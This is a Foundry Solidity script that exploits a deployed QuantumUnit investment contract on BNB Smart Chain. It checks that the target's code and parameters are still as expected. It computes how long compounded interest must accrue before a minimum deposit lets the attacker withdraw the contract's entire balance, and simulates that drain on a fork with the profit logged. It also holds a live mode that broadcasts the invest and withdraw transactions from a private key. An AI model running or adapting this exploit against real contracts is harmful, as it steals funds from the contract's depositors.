// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IQuantumUnit {
    function owner() external view returns (address);
    function tokenAddress() external view returns (address);
    function protocolFeePercent() external view returns (uint256);
    function refererFeePercent() external view returns (uint256);
    function withdrawFee() external view returns (uint256);
    function minInvestSum() external view returns (uint256);
    function minWithdrawSum() external view returns (uint256);
    function tokenReward() external view returns (uint256);
    function interestPerBlock() external view returns (uint256);
    function blockEverySecond() external view returns (uint256);
    function totalUsers() external view returns (uint256);
    function totalInvested() external view returns (uint256);
    function invest(address referer) external payable;
    function withdraw(uint256 sum) external;
    function getBalance(address adr) external view returns (uint256);
    function compounding(uint256 principal, uint256 ratio, uint256 n) external pure returns (uint256);
}

contract EX165Script is Script {
    address constant PROXY = 0x81889aeC6fDC400EC9786516c3adC14D59fc361E;
    address constant IMPL = 0x958c860C0195C0f66FBE46e3Bad2F416964C25e8;
    address constant QTOKEN = 0x7641a5ea7dFaFe7462936dFA880E456F7E3b5f4d;
    address constant QIMPL = 0x5d00d813e452f6De6614Ef77E6f5A60013a5D2AE;
    address constant OWNER = 0xf5B00836617791C8426818FED7021239694Aa177;
    uint256 constant EXPECTED_CHAIN_ID = 56;
    uint256 constant DEFAULT_FORK_BLOCK = 141276394;
    uint256 constant MIN_BALANCE_GUARD = 49045194336038784;
    bytes32 constant PROXY_CODEHASH = 0x3699eede0afdf6f3bd06fc73cf7ad43b3fcac4847cd6ab2571cbd3cfbb9badb4;
    bytes32 constant IMPL_CODEHASH = 0x6c6ab40795d754c8c2994e194926516943bd09873a86eff301883faf09d2955b;
    bytes32 constant TOKEN_IMPL_CODEHASH = 0x3cd8567b395ebbab931c624cd568180fbfbef859da05b9e8891334e664ad4fcb;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    IQuantumUnit constant QU = IQuantumUnit(PROXY);

    function _validateState() internal view {
        require(block.chainid == EXPECTED_CHAIN_ID, "wrong chain: need BSC 56");
        require(address(PROXY).codehash == PROXY_CODEHASH, "proxy code changed");
        require(address(IMPL).codehash == IMPL_CODEHASH, "implementation code changed");
        require(address(QTOKEN).codehash == PROXY_CODEHASH, "QU token proxy code changed");
        require(address(QIMPL).codehash == TOKEN_IMPL_CODEHASH, "QU token implementation code changed");
        require(address(uint160(uint256(vm.load(PROXY, IMPL_SLOT)))) == IMPL, "impl slot changed");
        require(QU.owner() == OWNER, "owner changed");
        require(QU.tokenAddress() == QTOKEN, "tokenAddress changed");
        require(QU.protocolFeePercent() == 5e16, "protocol fee changed");
        require(QU.refererFeePercent() == 5e16, "referer fee changed");
        require(QU.withdrawFee() == 1e17, "withdraw fee changed");
        require(QU.minInvestSum() == 1e16, "minInvestSum changed");
        require(QU.minWithdrawSum() == 5e15, "minWithdrawSum changed");
        require(QU.tokenReward() == 5e16, "tokenReward changed");
        require(QU.interestPerBlock() == 347222222200, "interestPerBlock changed");
        require(QU.blockEverySecond() == 3, "blockEverySecond changed");
        require(address(PROXY).balance >= MIN_BALANCE_GUARD, "contract balance below expected guard");
    }

    function _maxWithdrawSum(uint256 accounting, uint256 contractBal, uint256 fee) internal pure returns (uint256) {
        uint256 hi = accounting;
        uint256 lo = 0;
        for (uint256 i = 0; i < 100; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            uint256 payout = mid - (mid * fee / 1e18);
            if (payout <= contractBal) lo = mid; else hi = mid - 1;
        }
        return lo;
    }

    function _requiredPeriods(uint256 principal, uint256 contractBalAfter, uint256 fee) internal view returns (uint256) {
        uint256 ratio = QU.interestPerBlock();
        uint256 lo = 0;
        uint256 hi = 8_000_000;
        while (lo < hi) {
            uint256 mid = (lo + hi) / 2;
            uint256 acc = QU.compounding(principal, ratio, mid);
            uint256 sum = _maxWithdrawSum(acc, contractBalAfter, fee);
            uint256 payout = sum - (sum * fee / 1e18);
            if (payout >= contractBalAfter) hi = mid; else lo = mid + 1;
        }
        return lo;
    }

    function run() external {
        bool execute = vm.envOr("EXECUTE_ONCHAIN", false);
        if (!execute) {
            string memory rpc = vm.envOr("RPC_URL", string("https://bsc-rpc.publicnode.com"));
            uint256 forkBlock = vm.envOr("FORK_BLOCK", DEFAULT_FORK_BLOCK);
            vm.createSelectFork(rpc, forkBlock);
            _validateState();
            uint256 bal = address(PROXY).balance;
            uint256 D = QU.minInvestSum();
            uint256 fee = QU.withdrawFee();
            uint256 per = QU.blockEverySecond();
            uint256 n = _requiredPeriods(D, bal + D * 9 / 10, fee);
            console2.log("fork timestamp", block.timestamp);
            console2.log("contract balance wei", bal);
            console2.log("totalInvested wei", QU.totalInvested());
            console2.log("totalUsers", QU.totalUsers());
            console2.log("min periods", n);
            console2.log("min seconds", n * per);
            console2.log("projected maturity timestamp", block.timestamp + n * per);
            address attacker = vm.envOr("SIM_ATTACKER", address(0xBEEF));
            vm.deal(attacker, 10 ether);
            uint256 start = attacker.balance;
            uint256 deposit = QU.minInvestSum();
            vm.prank(attacker);
            QU.invest{value: deposit}(attacker);
            vm.warp(block.timestamp + n * per);
            uint256 accounting = QU.getBalance(attacker);
            uint256 contractBal = address(PROXY).balance;
            uint256 sum = _maxWithdrawSum(accounting, contractBal, QU.withdrawFee());
            uint256 payout = sum - (sum * QU.withdrawFee() / 1e18);
            require(payout == contractBal, "simulation cannot drain full contract balance");
            vm.prank(attacker);
            QU.withdraw(sum);
            uint256 profit = attacker.balance - start;
            console2.log("SIMULATION accounting wei", accounting);
            console2.log("SIMULATION withdraw sum wei", sum);
            console2.log("SIMULATION payout wei", payout);
            console2.log("SIMULATION profit wei", profit);
            require(profit > 0, "simulation not profitable");
        } else {
            string memory step = vm.envOr("STEP", string(""));
            _validateState();
            bool isInvest = keccak256(bytes(step)) == keccak256(bytes("invest"));
            bool isWithdraw = keccak256(bytes(step)) == keccak256(bytes("withdraw"));
            require(isInvest || isWithdraw, "STEP must be invest or withdraw");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            if (isInvest) {
                uint256 D = QU.minInvestSum();
                require(attacker.balance >= D + 1e14, "insufficient BNB for 0.01 deposit + gas");
                require(address(PROXY).balance >= MIN_BALANCE_GUARD, "contract balance below guard");
                vm.startBroadcast(pk);
                QU.invest{value: D}(attacker);
                vm.stopBroadcast();
                console2.log("BROADCAST invest 0.01 BNB, referer=self", attacker);
            } else {
                uint256 accounting = QU.getBalance(attacker);
                uint256 contractBal = address(PROXY).balance;
                require(contractBal > 0, "contract balance zero");
                uint256 fee = QU.withdrawFee();
                uint256 sum = _maxWithdrawSum(accounting, contractBal, fee);
                uint256 payout = sum - (sum * fee / 1e18);
                require(sum >= QU.minWithdrawSum(), "withdraw below minimum");
                require(payout == contractBal, "ABORT: maturity not reached; accounting cannot drain full contract balance");
                vm.startBroadcast(pk);
                QU.withdraw(sum);
                vm.stopBroadcast();
                console2.log("BROADCAST withdraw sum wei", sum);
                console2.log("payout wei", payout);
            }
        }
    }
}
